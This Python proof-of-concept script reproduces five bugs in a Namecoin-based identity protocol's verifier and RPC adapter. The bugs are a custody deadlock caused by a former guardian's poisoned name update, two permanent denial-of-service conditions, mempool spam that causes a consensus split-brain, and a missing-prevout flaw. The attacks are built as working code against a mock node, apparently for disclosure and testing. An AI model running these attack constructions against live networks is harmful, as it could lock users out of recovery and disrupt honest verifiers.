#!/usr/bin/env python3
"""
PoC 09: Custody Deadlock (`0x0c` Recovery & State-3 Emancipation Permanently Bricked)
and Four Live-Chain `ColdNamecoinObserver` (`tools/nc_rpc_adapter.py`) DoS / Split-Brain Bugs.

Targets:
  1. [BLOCKER] Custody Deadlock (`tools/seallink_verifier.py:5459-5496, 5732-5736`;
     `tools/nc_rpc_adapter.py:1420`):
     A former guardian (in State 3, locked out of `0x10` cancel!) OR a compromised `B_1`
     keyholder broadcasts a single `SIGHASH_ALL` update on `B_1` carrying a reserved
     forward-only `OP_RETURN 0x15` (or transferring `B_1` to a custom non-SealLink P2WSH
     -> `unknown_unspent_spk`), populating `cur_inc_hs` and causing `verify_origin_and_status`
     (L5735) to abort with `ORIGIN_STATUS_INCOMPLETE` BEFORE `0x0c` recovery can promote —
     permanently bricking `0x0c` recovery and State-3 emancipation!
  2. [BLOCKER] `nc_rpc_adapter.py:342-344, 1560-1562, 1601-1602, 1788-1855`:
     100% permanent `CHAIN_UNHEALTHY` (`node_reachable=False`) DoS on every honest `0x14`
     log at `seq >= 259` because `genesis_seal_outpoint` enters Step 4's `max_spend_hops=257`
     generic forward BFS instead of `max_log_chain_hops=4096`.
  3. [BLOCKER] `nc_rpc_adapter.py:1560-1572, 1002, 1796-1855`:
     Unprivileged third-party permanent `CHAIN_UNHEALTHY` DoS via anyone-can-spend `P2A`
     (`51024e73`) outputs: L1571 unconditionally re-adds `P2A` outputs to the spend queue,
     so any bystander sweeping `P2A` > 256 blocks later triggers `SPENDER_SCAN_LIMIT_EXCEEDED`
     -> `node_reachable=False`!
  4. [BLOCKER] `nc_rpc_adapter.py:1706, 1858-1904` + `seallink_verifier.py:5519-5521`:
     Unprivileged global-mempool `0x13` spam (`64` mempool txs pointing to `"a/00".."a/63"`)
     saturates Step 4b `max_hint_names=64` and silently `break`s with `node_reachable=True`,
     omitting `"id/victim-b2"` from `view["names"]` and causing `Tier1Verifier` to silently
     treat the victim's confirmed `0x13` rebind as inert (consensus split-brain)!
  5. [HIGH] `nc_rpc_adapter.py:1041-1079, 1905-1920, 2123-2211`:
     Partial `funding_prevouts` stub stored by `build_chain_view` causes `pre_effect_recheck`
     to omit `prevout_script_pubkey_hex` on a sibling change output, triggering false
     `CHAIN_TX_CONSTRUCTION` (`_tx_satisfies_witness_w == False`) on valid Witness-W spends!
"""
from __future__ import annotations

import copy
import sys
from pathlib import Path
from typing import Any

REPO = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(REPO / "tools"))

import nc_rpc_adapter as nca
import seallink_ref as sl
from seallink_verifier import (
    ALL_OPTIONAL_MODULES,
    ChainView,
    Tier1Verifier,
    make_name_history,
    make_segwit_input,
)

GENESIS = "000000000062b72c5e2ceb45fbc8587e807c155b0da735e6483dfba2f0a9c770"


def h32(label: str) -> str:
    return sl.sha256(f"poc09:{label}".encode("utf-8")).hex()


def bh(h: int) -> str:
    return h32(f"blk-{h}")


def kp(seed: str) -> dict[str, Any]:
    sk = sl.deterministic_privkey(f"poc09:{seed}")
    pk33 = sl.compressed_pubkey(sk)
    xonly = sl.xonly_pubkey(sk)
    owner_pol = {"kind": "key", "pk": pk33}
    spk = sl.compile_script_policy(owner_pol)[0].hex()
    return {"sk": sk, "pk33": pk33, "xonly": xonly, "owner_pol": owner_pol, "spk": spk}


def make_chain(tip_h: int = 750500, now: int = 1770000000) -> dict[str, Any]:
    tip_hash = bh(tip_h)
    return {
        "network": "main",
        "genesis": GENESIS,
        "tip_height": tip_h,
        "tip_hash": tip_hash,
        "tip_header_time": now - 60,
        "tip_median_time_past": now - 120,
        "tip_first_sight": now - 30,
        "best_header_height": tip_h,
        "in_ibd": False,
        "txindex": True,
        "node_reachable": True,
        "now": now,
        "clock_watermark": now - 100,
        "credible_utc_interval": [now - 60, now + 60],
        "observation_bracket": {
            "consistent": True,
            "start": {"hash": tip_hash, "height": tip_h},
            "end": {"hash": tip_hash, "height": tip_h},
        },
        "comparison_peers": [{"id": "peer-1", "healthy": True, "height": tip_h, "hash_at_tip": tip_hash}],
        "blocks": {bh(h): h for h in range(tip_h - 3000, tip_h + 1)},
        "block_times": {str(h): now - (tip_h - h) * 600 for h in range(tip_h - 3000, tip_h + 1)},
        "names": {},
        "name_registrations": {},
        "txs": {},
    }


def add_tx(ch: dict[str, Any], txid: str, height: int, outputs: dict[str, Any], *, inputs: list[dict[str, Any]] | None = None, opreturn_hex: str | None = None, version: int = 2) -> None:
    outs = copy.deepcopy(outputs)
    if opreturn_hex is not None:
        outs["0"] = {"script_pubkey_hex": opreturn_hex, "value_sat": 0}
    ch["txs"][txid] = {
        "txid": txid, "version": version, "confirmed_height": height, "block_hash": bh(height),
        "block_time": ch["block_times"][str(height)], "in_mempool": False,
        "inputs": inputs or [], "outputs": outs,
    }


# ------------------------------------------------------------------
# Part 1: Custody Deadlock — 0x0c Recovery & State-3 Emancipation Bricked
# ------------------------------------------------------------------
def test_custody_deadlock() -> None:
    print("=== 1. [BLOCKER] Custody Deadlock: Former Guardian Bricks State-3 0x0c Emancipation ===")
    ch = make_chain(tip_h=750500, now=1770000000)
    k_iss_o, k_iss_c = kp("iss-o"), kp("iss-c")
    k_disp, k_arb, k_chal = kp("disp"), kp("arb"), kp("chal")
    k_g1_o, k_g1_s = kp("g1-o"), kp("g1-s")
    k_w1_o, k_w2_o = kp("w1-o"), kp("w2-o")
    k_subj, k_rec_arb, k_rec_next = kp("subj"), kp("rec-arb"), kp("rec-next")
    k_fund = kp("fund")

    iss_reg = {"txid": h32("iss-fu"), "vout": 0}
    iss_pin = {"name": "id/registrar", "owner_policy": k_iss_o["owner_pol"], "registration": iss_reg}
    iss_rpin = {**iss_pin, "role_policy": {"m": 1, "pks": [k_iss_c["xonly"]]}}
    rec_iss = make_name_history("id/registrar", iss_reg, k_iss_o["owner_pol"], {"link": {"cred": k_iss_c["xonly"]}}, first_height=748000, update_height=748100)
    for u in rec_iss["updates"]:
        u["block_hash"] = bh(u["confirmed_height"])
        u["block_time"] = ch["block_times"][str(u["confirmed_height"])]
    ch["names"]["id/registrar"] = rec_iss
    ch["name_registrations"]["id/registrar"] = [rec_iss]

    # Majority timestamp already reached at height 749000 -> State 3 (0x10 cancel LOCKED OUT!)
    maj_salt = h32("maj-salt")
    maj_unix = ch["block_times"]["749000"]
    maj_comm = sl.clause_commit(maj_salt, {"majority_unix": maj_unix})

    rec_pol_0 = {"kind": "branch", "template": "both_of_2", "keys": sl.canonical_branch_pair(k_subj["pk33"], k_rec_arb["pk33"])}
    rec_pol_1 = rec_pol_0
    rec_spk_0 = sl.compile_script_policy(rec_pol_0)[0].hex()
    rec_spk_1 = rec_spk_0
    both_da = {"kind": "branch", "template": "both_of_2", "keys": sl.canonical_branch_pair(k_disp["pk33"], k_arb["pk33"])}
    both_da_spk = sl.compile_script_policy(both_da)[0].hex()
    bind_pol = k_iss_o["owner_pol"]
    bind_spk = k_iss_o["spk"]
    stat_pol = k_iss_o["owner_pol"]

    fund_tx = h32("cust-fund")
    add_tx(ch, fund_tx, 748150, {
        "0": {"script_pubkey_hex": k_fund["spk"], "value_sat": 10000},
        "1": {"script_pubkey_hex": k_fund["spk"], "value_sat": 10000},
        "2": {"script_pubkey_hex": k_fund["spk"], "value_sat": 10000},
        "3": {"script_pubkey_hex": k_fund["spk"], "value_sat": 10000},
        "4": {"script_pubkey_hex": k_fund["spk"], "value_sat": 10000},
    })
    fi = lambda v: make_segwit_input(fund_tx, v, witness_extra=[k_fund["pk33"]], prevout_script_pubkey_hex=k_fund["spk"])

    st_tx, ro_tx, sl_tx, rec_tx, bind_seal_tx = h32("st-tx"), h32("ro-tx"), h32("sl-tx"), h32("rec-tx"), h32("bind-seal-tx")
    add_tx(ch, st_tx, 748200, {"0": {"script_pubkey_hex": k_iss_o["spk"], "value_sat": 1000}}, inputs=[fi(0)])
    add_tx(ch, ro_tx, 748200, {"0": {"script_pubkey_hex": both_da_spk, "value_sat": 1000}}, inputs=[fi(1)])
    add_tx(ch, sl_tx, 748200, {"0": {"script_pubkey_hex": both_da_spk, "value_sat": 1000}}, inputs=[fi(2)])

    b1_reg = {"txid": h32("b1-fu"), "vout": 0}
    b1_atx = h32("b1-bind-tx")
    add_tx(ch, bind_seal_tx, 748200, {"0": {"script_pubkey_hex": bind_spk, "value_sat": 1000, "spent_by_txid": b1_atx}}, inputs=[fi(4)])

    orig_p = {
        "binding_seal": {"script_policy": bind_pol, "txid": bind_seal_tx, "vout": 0},
        "claims": {
            "intended_name": "id/ward1",
            "intended_owner_policy": k_w1_o["owner_pol"],
            "majority_commitment": maj_comm,
        },
        "genesis": GENESIS,
        "guardian_policy": {
            "appointment_delay_blocks": 144,
            "arbiter_pk": k_arb["pk33"],
            "challenger_pk": k_chal["pk33"],
            "disposer_pk": k_disp["pk33"],
            "quorums": {
                "contract_assent": {"den": 1, "min": 1, "num": 1},
                "custody_change": {"den": 1, "min": 1, "num": 1},
                "effect_grant": {"den": 1, "min": 1, "num": 1},
                "routine_read": {"den": 1, "min": 1, "num": 1},
            },
            "revision": 1,
            "revision_size": 1,
            "roster_seal": {"script_policy": both_da, "txid": ro_tx, "vout": 0},
            "slots": [
                {
                    "initial_guardian_commitment": sl.clause_commit(h32("g1-salt"), {"name": "id/g1", "owner_policy": k_g1_o["owner_pol"], "registration": {"txid": h32("g1-fu"), "vout": 0}}),
                    "slot": 1,
                    "vacant_utxo": {"txid": sl_tx, "vout": 0},
                }
            ],
        },
        "issuer": iss_rpin,
        "name_recovery": {
            "arbiter_pk": k_rec_arb["pk33"],
            "delay_blocks": 144,
            "disposer_pk": k_subj["pk33"],
            "mode": "dual_party_delayed",
            "recovery_seal": {"script_policy": rec_pol_0, "txid": rec_tx, "vout": 0},
        },
        "network": "main",
        "origin_class": "person",
        "request_sha256": h32("orig-req"),
        "status_seal": {"script_policy": stat_pol, "txid": st_tx, "vout": 0},
        "subject_initial_key": k_subj["xonly"],
        "type": "seallink-origin/1",
    }
    orig_env = sl.sign_envelope(orig_p, [k_iss_c["sk"]])
    oid = sl.object_id(orig_p)
    orig_atx = h32("orig-anchor")
    add_tx(ch, orig_atx, 748250, {}, inputs=[fi(3)], opreturn_hex=sl.encode_opreturn(0x09, sl.content_addr(orig_env)).hex())

    # Initial binding B_1 (id/ward1) held by former guardian k_w1_o
    b1_obj = {
        "binding_mode": "initial", "genesis": GENESIS, "name": "id/ward1", "network": "main",
        "origin_id": oid, "owner_policy": k_w1_o["owner_pol"], "registration": b1_reg,
        "seq": 1, "type": "seallink-name-binding/1",
    }
    b1_id = sl.object_id(b1_obj)
    add_tx(ch, b1_atx, 748300, {}, inputs=[make_segwit_input(bind_seal_tx, 0, witness_extra=[k_iss_o["pk33"]], prevout_script_pubkey_hex=bind_spk)], opreturn_hex=sl.encode_opreturn(0x0c, sl.content_addr(b1_obj)).hex())

    # Recovery binding B_2 (id/adult1) owned by subject k_subj (intended_owner_policy)
    b2_reg = {"txid": h32("b2-fu"), "vout": 0}
    b2_obj = {
        "binding_mode": "recovery", "genesis": GENESIS, "name": "id/adult1", "network": "main",
        "next_recovery_policy": rec_pol_1, "next_recovery_vout": 1,
        "origin_id": oid, "owner_policy": k_subj["owner_pol"], "registration": b2_reg,
        "seq": 2, "supersedes_binding_id": b1_id, "type": "seallink-name-binding/1",
    }
    b2_id = sl.object_id(b2_obj)
    b2_atx = h32("b2-rec-tx")
    rec_ws_0 = sl.compile_script_policy(rec_pol_0)[1]
    assert rec_ws_0 is not None
    add_tx(ch, rec_tx, 748200, {"0": {"script_pubkey_hex": rec_spk_0, "value_sat": 1000, "spent_by_txid": b2_atx}}, inputs=[fi(0)])
    # Subject + Arbiter open 0x0c recovery at h=749100 (State 3, after majority at 749000!), matures at 749244!
    add_tx(
        ch, b2_atx, 749100,
        {"1": {"script_pubkey_hex": rec_spk_1, "value_sat": 1000}},
        inputs=[make_segwit_input(rec_tx, 0, witness_extra=[rec_ws_0.hex()], prevout_script_pubkey_hex=rec_spk_0)],
        opreturn_hex=sl.encode_opreturn(0x0c, sl.content_addr(b2_obj)).hex(),
    )

    # Clean histories for B_1 and B_2 (B_2 has link.origin + self-update at 749250)
    def _set_names(target_ch: dict[str, Any], b1_extra: list[dict[str, Any]] | None = None) -> None:
        r1 = make_name_history(
            "id/ward1", b1_reg, k_w1_o["owner_pol"], {"link": {"origin": oid}},
            first_height=748300, update_height=748400, extra_updates=b1_extra,
        )
        for u in r1["updates"]:
            u["block_hash"] = bh(u["confirmed_height"])
            u["block_time"] = target_ch["block_times"][str(u["confirmed_height"])]
        r2 = make_name_history(
            "id/adult1", b2_reg, k_subj["owner_pol"], {"link": {"origin": oid}},
            first_height=749050, update_height=749250,
        )
        for u in r2["updates"]:
            u["block_hash"] = bh(u["confirmed_height"])
            u["block_time"] = target_ch["block_times"][str(u["confirmed_height"])]
        target_ch["names"]["id/ward1"] = r1
        target_ch["name_registrations"]["id/ward1"] = [r1]
        target_ch["names"]["id/adult1"] = r2
        target_ch["name_registrations"]["id/adult1"] = [r2]

    _set_names(ch)
    v = Tier1Verifier(trusted_origin_issuer_pins=[iss_pin], enabled_modules=ALL_OPTIONAL_MODULES, enforce_schemas=True, require_jsonschema=True)
    ob = {
        "majority_salt_hex": maj_salt,
        "name_binding": b1_obj,
        "name_binding_txid": b1_atx,
        "opened_majority_unix": maj_unix,
        "origin": orig_env,
        "origin_anchor_txid": orig_atx,
        "recovery_bindings": [b2_obj],
    }

    # Baseline: Clean State-3 0x0c emancipation succeeds!
    st_ok, err_ok = v.verify_origin_and_status(ob, ChainView(ch))
    print(f"1a. Baseline clean State-3 0x0c emancipation: err={err_ok}, capacity={st_ok['capacity'] if st_ok else None}, binding={st_ok['binding']['name'] if st_ok else None}")
    assert err_ok is None and st_ok is not None and st_ok["capacity"] == "autonomous" and st_ok["binding"]["name"] == "id/adult1"

    # Attack 1: Former guardian broadcasts a single SIGHASH_ALL update on B_1 carrying reserved forward-only 0x15 OP_RETURN!
    ch_atk1 = copy.deepcopy(ch)
    frame_0x15 = (bytes([0x6A, 0x05]) + b"SLNK" + bytes([0x15, 0x22, 0x01]) + bytes.fromhex("ab" * 32) + bytes([0x00])).hex()
    _set_names(ch_atk1, b1_extra=[{"txid": h32("b1-poison-0x15"), "confirmed_height": 749150, "value": {"link": {"origin": oid}}, "opreturn_hex": frame_0x15}])
    st_a1, err_a1 = v.verify_origin_and_status(ob, ChainView(ch_atk1))
    print(f"1b. After former guardian puts reserved 0x15 frame on B_1 (h=749150, State 3): st={st_a1}, err={err_a1}")
    assert st_a1 is None and err_a1 == "ORIGIN_STATUS_INCOMPLETE"

    # Attack 2: Former guardian transfers B_1 to a custom non-SealLink P2WSH (`unknown_unspent_spk`) and spends it once!
    ch_atk2 = copy.deepcopy(ch)
    _set_names(ch_atk2)
    b1_upds = ch_atk2["names"]["id/ward1"]["updates"]
    custom_ws = b"\x51\x75" + bytes([33]) + bytes.fromhex(k_w1_o["pk33"]) + b"\xac"  # OP_1 OP_DROP <pk> OP_CHECKSIG
    assert sl.parse_p2wsh_owner_policy(custom_ws) is None
    custom_spk = bytes([0x00, 32]) + sl.sha256(custom_ws)
    unk_pol = {"kind": "unknown_unspent_spk", "spk_hex": custom_spk.hex()}
    tx_to_custom = h32("b1-to-custom-p2wsh")
    tx_from_custom = h32("b1-from-custom-p2wsh")
    b1_upds.append({
        "txid": tx_to_custom, "vout": 0, "op": "NAME_UPDATE",
        "confirmed_height": 749120, "block_hash": bh(749120), "block_time": ch_atk2["block_times"]["749120"],
        "output_script_hex": sl.encode_name_output("NAME_UPDATE", custom_spk, name=b"id/ward1", value=b"{}").hex(),
        "owner_policy": unk_pol,
        "prev_input": {"txid": b1_upds[-1]["txid"], "vout": 0, "witness_policy": k_w1_o["owner_pol"], "sighash_bytes": [0x01]},
    })
    b1_upds.append({
        "txid": tx_from_custom, "vout": 0, "op": "NAME_UPDATE",
        "confirmed_height": 749150, "block_hash": bh(749150), "block_time": ch_atk2["block_times"]["749150"],
        "output_script_hex": sl.encode_name_output("NAME_UPDATE", custom_spk, name=b"id/ward1", value=b"{}").hex(),
        "owner_policy": unk_pol,
        "prev_input": {"txid": tx_to_custom, "vout": 0, "witness_policy": unk_pol, "sighash_bytes": [0x01]},
    })
    st_a2, err_a2 = v.verify_origin_and_status(ob, ChainView(ch_atk2))
    print(f"1c. After former guardian transfers B_1 to custom P2WSH (unknown_unspent_spk): st={st_a2}, err={err_a2}")
    assert st_a2 is None and err_a2 == "ORIGIN_STATUS_INCOMPLETE"


# ------------------------------------------------------------------
# Mock Namecoin Core RPC backend for ColdNamecoinObserver tests
# ------------------------------------------------------------------
class MockNode:
    def __init__(self, tip_height: int = 300, base_time: int = 1770000000) -> None:
        self.tip_height = tip_height
        self.base_time = base_time
        self.blocks: dict[int, dict[str, Any]] = {}
        self.blocks_by_hash: dict[str, dict[str, Any]] = {}
        self.txs: dict[str, dict[str, Any]] = {}
        self.mempool: list[str] = []
        self.utxos: dict[tuple[str, int], dict[str, Any]] = {}
        self.name_histories: dict[str, list[dict[str, Any]]] = {}
        for h in range(0, tip_height + 1):
            bhash = bh(h)
            blk = {"hash": bhash, "height": h, "time": base_time + h * 600, "mediantime": base_time + max(0, h - 5) * 600, "tx": []}
            self.blocks[h] = blk
            self.blocks_by_hash[bhash] = blk

    def add_confirmed_tx(self, txid: str, height: int, vin: list[dict[str, Any]], vout: list[dict[str, Any]], *, version: int = 2) -> None:
        blk = self.blocks[height]
        txd = {"txid": txid, "version": version, "vin": vin, "vout": vout, "blockhash": blk["hash"], "confirmations": self.tip_height - height + 1}
        self.txs[txid] = txd
        blk["tx"].append(txd)
        for vi in vin:
            if "txid" in vi:
                self.utxos.pop((vi["txid"], int(vi["vout"])), None)
        for vo in vout:
            spk = vo["scriptPubKey"]["hex"]
            if not spk.startswith("6a"):
                self.utxos[(txid, int(vo["n"]))] = {"scriptPubKey": vo["scriptPubKey"], "confirmations": self.tip_height - height + 1}

    def add_mempool_tx(self, txid: str, vin: list[dict[str, Any]], vout: list[dict[str, Any]], *, version: int = 2) -> None:
        txd = {"txid": txid, "version": version, "vin": vin, "vout": vout}
        self.txs[txid] = txd
        self.mempool.append(txid)
        for vi in vin:
            if "txid" in vi:
                self.utxos.pop((vi["txid"], int(vi["vout"])), None)
        for vo in vout:
            spk = vo["scriptPubKey"]["hex"]
            if not spk.startswith("6a"):
                self.utxos[(txid, int(vo["n"]))] = {"scriptPubKey": vo["scriptPubKey"], "confirmations": 0}

    def rpc(self, method: str, *params: Any) -> Any:
        if method == "getblockchaininfo":
            tip = self.blocks[self.tip_height]
            return {"chain": "regtest", "blocks": self.tip_height, "headers": self.tip_height, "bestblockhash": tip["hash"], "mediantime": tip["mediantime"], "initialblockdownload": False}
        if method == "getindexinfo":
            return {"txindex": {"synced": True, "best_block_height": self.tip_height}}
        if method == "getblockhash":
            h = int(params[0])
            if h not in self.blocks:
                raise RuntimeError("RPC -8: Block height out of range")
            return self.blocks[h]["hash"]
        if method == "getblockheader":
            bhash = str(params[0])
            if bhash not in self.blocks_by_hash:
                raise RuntimeError("RPC -5: Block not found")
            blk = self.blocks_by_hash[bhash]
            return {"hash": blk["hash"], "height": blk["height"], "time": blk["time"], "mediantime": blk["mediantime"], "confirmations": self.tip_height - blk["height"] + 1}
        if method == "getblock":
            blk = self.blocks_by_hash[str(params[0])]
            return blk
        if method == "getrawmempool":
            return list(self.mempool)
        if method == "getrawtransaction":
            tid = str(params[0])
            if tid not in self.txs:
                raise RuntimeError("RPC -5: No such mempool or blockchain transaction")
            return copy.deepcopy(self.txs[tid])
        if method == "gettxout":
            return copy.deepcopy(self.utxos.get((str(params[0]), int(params[1]))))
        if method == "gettxspendingprevout":
            raise RuntimeError("RPC -32601: Method not found")
        if method == "name_history":
            nm = str(params[0])
            if nm not in self.name_histories:
                raise RuntimeError("RPC -4: name not found")
            return copy.deepcopy(self.name_histories[nm])
        raise RuntimeError(f"Unsupported RPC {method}")


def make_obs(node: MockNode) -> nca.ColdNamecoinObserver:
    return nca.ColdNamecoinObserver(
        node.rpc,
        [("peer-1", node.rpc)],
        network="regtest",
        clock_mode="regtest_deterministic",
        allow_local_clock_for_testing=True,
    )


def dummy_wit(key_info: dict[str, Any]) -> list[str]:
    sig_hex = make_segwit_input("00" * 32, 0, witness_extra=[key_info["pk33"]])["witness"][0]
    return [sig_hex, key_info["pk33"]]


# ------------------------------------------------------------------
# Part 2: nc_rpc_adapter 0x14 Log DoS at seq >= 259
# ------------------------------------------------------------------
def test_adapter_0x14_seq259_dos() -> None:
    print("\n=== 2. [BLOCKER] nc_rpc_adapter: Permanent CHAIN_UNHEALTHY DoS on Honest 0x14 Log at seq=259 ===")
    k = kp("log259")
    for count in (256, 259):
        node = MockNode(tip_height=count + 20)
        gen_tx = h32(f"gen-{count}")
        node.add_confirmed_tx(gen_tx, 5, [], [{"n": 0, "value_sat": 1000, "scriptPubKey": {"hex": k["spk"]}}])
        prev_tx, prev_v = gen_tx, 0
        for seq in range(1, count + 1):
            txid = h32(f"cp-{count}-{seq}")
            opret = sl.encode_opreturn(0x14, h32(f"caddr-{seq}")).hex()
            node.add_confirmed_tx(
                txid, 5 + seq,
                [{"txid": prev_tx, "vout": prev_v, "scriptSig": {"hex": ""}, "txinwitness": dummy_wit(k)}],
                [
                    {"n": 0, "value_sat": 0, "scriptPubKey": {"hex": opret}},
                    {"n": 1, "value_sat": 1000, "scriptPubKey": {"hex": k["spk"]}},
                ],
            )
            prev_tx, prev_v = txid, 1
        obs = make_obs(node)
        view = obs.build_chain_view(wire_objects=[{"genesis_seal_outpoint": {"txid": gen_tx, "vout": 0}}])
        print(f"2. Honest 0x14 log with seq={count} checkpoints: node_reachable={view['node_reachable']}")
        if count == 256:
            assert view["node_reachable"] is True
        else:
            assert view["node_reachable"] is False


# ------------------------------------------------------------------
# Part 3: nc_rpc_adapter Unprivileged P2A Permanent DoS
# ------------------------------------------------------------------
def test_adapter_p2a_dos() -> None:
    print("\n=== 3. [BLOCKER] nc_rpc_adapter: Unprivileged Third-Party Permanent DoS via P2A Output ===")
    k = kp("p2a-log")
    node = MockNode(tip_height=300)
    gen_tx = h32("p2a-gen")
    eol_tx = h32("p2a-eol")
    sweep_tx = h32("p2a-bystander-sweep")
    p2a_hex = sl.P2A_SCRIPTPUBKEY.hex()  # "51024e73"

    node.add_confirmed_tx(gen_tx, 5, [], [{"n": 0, "value_sat": 1000, "scriptPubKey": {"hex": k["spk"]}}])
    node.add_confirmed_tx(
        eol_tx, 10,
        [{"txid": gen_tx, "vout": 0, "scriptSig": {"hex": ""}, "txinwitness": dummy_wit(k)}],
        [
            {"n": 0, "value_sat": 0, "scriptPubKey": {"hex": sl.encode_opreturn(0x14, h32("eol-cp")).hex()}},
            {"n": 1, "value_sat": 240, "scriptPubKey": {"hex": p2a_hex}},
        ],
    )
    # Unprivileged bystander sweeps the anyone-can-spend P2A output 265 blocks later (> max_spender_scan_blocks=256)!
    node.add_confirmed_tx(
        sweep_tx, 275,
        [{"txid": eol_tx, "vout": 1, "scriptSig": {"hex": ""}, "txinwitness": []}],
        [{"n": 0, "value_sat": 200, "scriptPubKey": {"hex": k["spk"]}}],
    )
    obs = make_obs(node)
    view = obs.build_chain_view(wire_objects=[{"genesis_seal_outpoint": {"txid": gen_tx, "vout": 0}}])
    print(f"3. Honest 0x14 EOL checkpoint whose P2A vout=1 was swept at +265 blocks: node_reachable={view['node_reachable']}")
    assert view["node_reachable"] is False


# ------------------------------------------------------------------
# Part 4: nc_rpc_adapter Global-Mempool 0x13 Spam -> Silent Split-Brain
# ------------------------------------------------------------------
def test_adapter_mempool_0x13_spam() -> None:
    print("\n=== 4. [BLOCKER] nc_rpc_adapter: Unprivileged Mempool 0x13 Spam Causes Silent Split-Brain ===")
    k1, k2, k_spam = kp("vic-b1"), kp("vic-b2"), kp("spam-nm")
    node = MockNode(tip_height=50)
    spk1, spk2, spks = bytes.fromhex(k1["spk"]), bytes.fromhex(k2["spk"]), bytes.fromhex(k_spam["spk"])

    # Confirmed id/victim-b1 & id/victim-b2
    b1_fu = h32("vb1-fu")
    b2_fu = h32("vb2-fu")
    b1_13 = h32("vb1-13")
    node.add_confirmed_tx(b1_fu, 10, [], [{"n": 0, "value_sat": 1000, "scriptPubKey": {"hex": sl.encode_name_output("NAME_FIRSTUPDATE", spk1, name=b"id/victim-b1", rand=b"\x01" * 20, value=b"{}").hex()}}], version=0x7100)
    node.add_confirmed_tx(b2_fu, 12, [], [{"n": 0, "value_sat": 1000, "scriptPubKey": {"hex": sl.encode_name_output("NAME_FIRSTUPDATE", spk2, name=b"id/victim-b2", rand=b"\x02" * 20, value=b"{}").hex()}}], version=0x7100)
    frame_vic = sl.encode_opreturn(0x13, h32("vb2-cand"), b2_reg_txid_hex=b2_fu, b2_reg_vout=0, delay_blocks=144).hex()
    node.add_confirmed_tx(
        b1_13, 15,
        [{"txid": b1_fu, "vout": 0, "scriptSig": {"hex": ""}, "txinwitness": dummy_wit(k1)}],
        [
            {"n": 0, "value_sat": 0, "scriptPubKey": {"hex": frame_vic}},
            {"n": 1, "value_sat": 1000, "scriptPubKey": {"hex": sl.encode_name_output("NAME_UPDATE", spk1, name=b"id/victim-b1", value=b"{}").hex()}},
        ],
        version=0x7100,
    )
    node.name_histories["id/victim-b1"] = [
        {"txid": b1_fu, "vout": 0, "height": 10},
        {"txid": b1_13, "vout": 1, "height": 15},
    ]
    node.name_histories["id/victim-b2"] = [{"txid": b2_fu, "vout": 0, "height": 12}]

    # Node A (clean mempool): discovers id/victim-b2!
    v_clean = make_obs(node).build_chain_view(extra_names=["id/victim-b1"])
    print(f"4a. Clean mempool: node_reachable={v_clean['node_reachable']}, 'id/victim-b2' discovered={'id/victim-b2' in v_clean['names']}")
    assert v_clean["node_reachable"] is True and "id/victim-b2" in v_clean["names"]

    # Attacker creates 64 unrelated names "a/00".."a/63" + 64 unprivileged mempool 0x13 spam txs!
    for i in range(64):
        nm = f"a/{i:02d}"
        fu_tx = h32(f"spam-fu-{i}")
        node.add_confirmed_tx(fu_tx, 10, [], [{"n": 0, "value_sat": 1000, "scriptPubKey": {"hex": sl.encode_name_output("NAME_FIRSTUPDATE", spks, name=nm.encode(), rand=bytes([i]) * 20, value=b"{}").hex()}}], version=0x7100)
        node.name_histories[nm] = [{"txid": fu_tx, "vout": 0, "height": 10}]
        sp_frame = sl.encode_opreturn(0x13, h32(f"spam-cand-{i}"), b2_reg_txid_hex=fu_tx, b2_reg_vout=0, delay_blocks=144).hex()
        node.add_mempool_tx(h32(f"spam-mp-{i}"), [], [{"n": 0, "value_sat": 0, "scriptPubKey": {"hex": sp_frame}}])

    # Node B (same confirmed chain + 64 mempool spam txs): silently drops id/victim-b2 while keeping node_reachable=True!
    v_spam = make_obs(node).build_chain_view(extra_names=["id/victim-b1"])
    print(f"4b. +64 mempool 0x13 spam txs: node_reachable={v_spam['node_reachable']}, 'id/victim-b2' discovered={'id/victim-b2' in v_spam['names']}")
    assert v_spam["node_reachable"] is True and "id/victim-b2" not in v_spam["names"]


# ------------------------------------------------------------------
# Part 5: nc_rpc_adapter Partial funding_prevouts Stub -> False CHAIN_TX_CONSTRUCTION
# ------------------------------------------------------------------
def test_adapter_partial_funding_stub() -> None:
    print("\n=== 5. [HIGH] nc_rpc_adapter: Partial funding_prevouts Stub Breaks Witness-W in pre_effect_recheck ===")
    k = kp("stub")
    node = MockNode(tip_height=50)
    tx_fund = h32("stub-fund")
    tx_seal = h32("stub-seal")
    tx_spend = h32("stub-spend")
    node.add_confirmed_tx(
        tx_fund, 10, [],
        [
            {"n": 0, "value_sat": 2000, "scriptPubKey": {"hex": k["spk"]}},
            {"n": 1, "value_sat": 5000, "scriptPubKey": {"hex": k["spk"]}},  # wallet change!
        ],
    )
    node.add_confirmed_tx(
        tx_seal, 15,
        [{"txid": tx_fund, "vout": 0, "scriptSig": {"hex": ""}, "txinwitness": dummy_wit(k)}],
        [{"n": 0, "value_sat": 1000, "scriptPubKey": {"hex": k["spk"]}}],
    )
    obs = make_obs(node)
    v_init = obs.build_chain_view(extra_outpoints=[(tx_seal, 0)])
    print(f"5a. Initial build_chain_view: tx_fund outputs={list(v_init['txs'][tx_fund]['outputs'].keys())} (partial stub missing vout '1')")
    assert list(v_init["txs"][tx_fund]["outputs"].keys()) == ["0"]

    # Legitimate Witness-W spend spends BOTH (tx_seal, 0) AND change (tx_fund, 1)
    node.add_mempool_tx(
        tx_spend,
        [
            {"txid": tx_seal, "vout": 0, "scriptSig": {"hex": ""}, "txinwitness": dummy_wit(k)},
            {"txid": tx_fund, "vout": 1, "scriptSig": {"hex": ""}, "txinwitness": dummy_wit(k)},
        ],
        [{"n": 0, "value_sat": 5500, "scriptPubKey": {"hex": k["spk"]}}],
    )
    v_fresh = obs.pre_effect_recheck(v_init, [(tx_seal, 0)])
    ver = Tier1Verifier(pinned_network="regtest", pinned_genesis=bh(0))
    ok_w = ver._tx_satisfies_witness_w(v_fresh["txs"][tx_spend], ChainView(v_fresh))
    print(f"5b. After pre_effect_recheck: tx_fund outputs={list(v_fresh['txs'][tx_fund]['outputs'].keys())}, inp[1].prevout_script_pubkey_hex={v_fresh['txs'][tx_spend]['inputs'][1].get('prevout_script_pubkey_hex')}, _tx_satisfies_witness_w={ok_w}")
    assert ok_w is False


def main() -> None:
    test_custody_deadlock()
    test_adapter_0x14_seq259_dos()
    test_adapter_p2a_dos()
    test_adapter_mempool_0x13_spam()
    test_adapter_partial_funding_stub()
    print("\nPOC 09 CONFIRMED: custody deadlock & all 4 nc_rpc_adapter DoS/split-brain bugs reproduced!")


if __name__ == "__main__":
    main()
